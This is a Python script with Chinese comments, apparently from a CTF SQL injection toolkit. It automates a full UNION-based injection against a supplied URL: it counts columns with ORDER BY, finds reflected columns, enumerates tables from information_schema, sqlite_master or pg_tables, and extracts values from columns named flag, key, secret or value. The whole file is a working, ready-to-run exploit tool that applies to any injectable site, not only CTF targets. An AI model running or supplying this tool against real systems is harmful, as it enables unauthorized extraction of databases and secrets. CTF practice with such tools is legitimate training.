#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
一把梭 —— 从注入点直接摸到 flag
------------------------------------------------------------------
给一个 URL，按 UNION 路线自动走：定列数 → 找回显列 → 列表 → 找 flag 列 → 抓值 → 正则取 flag。
全程不交互，失败会告诉你在哪一步断的、下一步该换哪个脚本。
"""
import argparse, re, urllib.parse

FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,20}\{[^}\n]{4,120}\}")

def build(url, key, orig, payload, comment, quote, empty_left=False):
    return build_inject_url(url, key, orig, payload, comment, quote, empty_left=empty_left)

def wraps(expr):
    # 只接受"有明确边界"的包裹：拿不到 ~ 就当失败，绝不退回整页文本
    return ["concat(0x7e,(%s),0x7e)" % expr, "('~'||(%s)||'~')" % expr]

def unwrap(t):
    if not t:
        return None
    i = t.find("~")
    if i >= 0:
        j = t.find("~", i + 1)
        if j > i:
            return t[i + 1:j]
    return None

def main():
    ap = argparse.ArgumentParser(
        description="一把梭：自动走 UNION 路线把 flag 摸出来。",
        epilog="例：python 11_ctf/flag_hunt.py --url \"http://t/item?id=1\" --param id --quote \"\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--max-cols", type=int, default=20, help="最多试到几列，默认 20")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--proxy", help="代理")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = parse_cli_headers(a.header, a.cookie)

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = qs.get(key, ["1"])[0] or "1"

    def send(payload, empty_left=False):
        url_x = build(a.url, key, orig, payload, a.comment, a.quote, empty_left=empty_left)
        r = http(url_x, headers=hd, proxy=a.proxy, timeout=a.timeout, retries=1)
        if r.status == 0:   # 超时/断网再给一次机会；仍失败交给调用方，不许当成 SQL 证据
            r = http(url_x, headers=hd, proxy=a.proxy, timeout=a.timeout, retries=2)
        return r

    baseline = send("")
    if baseline.status == 0:
        die("目标连不上")
    info("基线长度 %d" % baseline.length)

    def is_err(r):
        return is_db_error(r.text) or r.status >= 500

    # 1. 定列数
    print()
    info("第 1 步：用 ORDER BY 定列数")
    cols = None
    for n in range(1, a.max_cols + 1):
        r = send(" ORDER BY %d" % n)
        if r.status == 0:
            die("ORDER BY %d 请求超时（网络失败，不是 SQL 报错）。重试或加大 --timeout" % n)
        if is_err(r):
            cols = n - 1
            ok("列数 = %d（ORDER BY %d 才开始报错）" % (cols, n))
            break
    if not cols:
        bad("ORDER BY 一直不报错（可能不是数字型/不返回错误）。换 02_union/orderby_probe.py 或直接试 3、4 列")
        return
    if cols < 1:
        die("确定不出列数，先手动确认注入点是否可用")

    # 2. 找回显列
    print()
    info("第 2 步：找回显列")
    # 用带引号的字符串标记：0x 十六进制在 sqlite 里是 blob，页面会显示成 b'm1' 认不出来
    marks = ["'m%d'" % (i + 1) for i in range(cols)]
    payload = " UNION SELECT " + ",".join(marks)
    # 关键：先让原查询空掉（AND 1=2）。否则原记录可能排在 UNION 行前面，
    # 被 LIMIT 0,1 / fetchone 取走，页面只显示原记录 → 误判“没有回显列”。
    r = send(payload, empty_left=True)
    if r.status == 0:
        die("找回显列请求超时（网络失败），重试或加大 --timeout")
    if is_err(r) or not any(("m%d" % (i + 1)) in (r.text or "") for i in range(cols)):
        r2 = send(payload, empty_left=False)
        if r2.status != 0 and not is_err(r2) and any(("m%d" % (i + 1)) in (r2.text or "") for i in range(cols)):
            r = r2
    hitcols = []
    for i in range(cols):
        tag = "m%d" % (i + 1)
        if tag in (r.text or ""):
            hitcols.append(i + 1)
    if not hitcols:
        bad("回显列没找到。可能页面不回显、或用 JSON 输出。换 03_error 或 04_bool")
        return
    ok("回显列：%s" % ", ".join(str(c) for c in hitcols))
    pos = hitcols[0]

    def q(expr):
        for empty_left in (True, False):
            for w in wraps(expr):
                page = ["NULL"] * cols
                page[pos - 1] = w
                r = send(" UNION SELECT " + ",".join(page), empty_left=empty_left)
                if r.status == 0 or is_err(r):
                    continue
                v = unwrap(r.text or "")
                if v is not None and v != "":
                    return v
        return None

    # 3. 列表
    print()
    info("第 3 步：列表")
    tables = (q("(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())")
              or q("(SELECT group_concat(name) FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')")
              or q("(SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public')"))
    if not tables:
        bad("表名取不到。可能账号没 information_schema 权限，换 04_bool 盲取")
        return
    tables = [t for t in tables.split(",") if t and not t.startswith("sqlite_")]
    ok("表：%s" % ", ".join(tables))

    # 4. 逐表找 flag 列并取数据
    print()
    info("第 4 步：找 flag")
    found = []
    for t in tables:
        coltxt = (q("(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='%s')" % t)
                  or q("(SELECT group_concat(name) FROM pragma_table_info('%s'))" % t)
                  or q("(SELECT group_concat(sql) FROM sqlite_master WHERE type='table' AND name='%s')" % t) or "")
        if not coltxt:
            continue
        # sqlite 返回的是 CREATE TABLE 语句，统一用公共解析器抠列名（能处理 DECIMAL(10,2) 与表级约束）
        if "CREATE TABLE" in coltxt.upper():
            cn = sqlite_ddl_columns(coltxt)
        else:
            cn = [x for x in coltxt.split(",") if x]
        flagcols = [c for c in cn if "flag" in c.lower() or "key" in c.lower()
                    or "secret" in c.lower() or "value" in c.lower()]
        pick = flagcols or cn[-1:]
        info("  %s → 列 %s%s" % (t, ",".join(cn)[:80], ("（重点：%s）" % ",".join(pick)) if flagcols else ""))
        for c in pick:
            # 内部分隔符不能用 ~：外层包裹也用 ~ 当边界，多行会被 unwrap() 截断成第一行
            v = q("(SELECT group_concat(%s,'|||') FROM %s)" % (c, t))
            if not v:
                continue
            for piece in v.split("|||"):
                m = FLAG_RE.search(piece or "")
                if m:
                    found.append({"table": t, "column": c, "flag": m.group(0), "raw": piece[:200]})

    print()
    if found:
        for f in found:
            ok("%s.%s → %s" % (f["table"], f["column"], f["flag"]))
        print()
        print(BOLD + "FLAG: " + found[0]["flag"] + RESET)
    else:
        warn("没直接抓到 flag 样式的值。可能：flag 在别的表/字段名不含 flag，或需要多行数据")
        info("下一步：07_dump/schema_dump.py 看全结构 → 07_dump/data_export.py 拉整表")
    if a.json:
        json_out({"url": a.url, "cols": cols, "pos": pos, "tables": tables, "found": found})

if __name__ == "__main__":
    main()
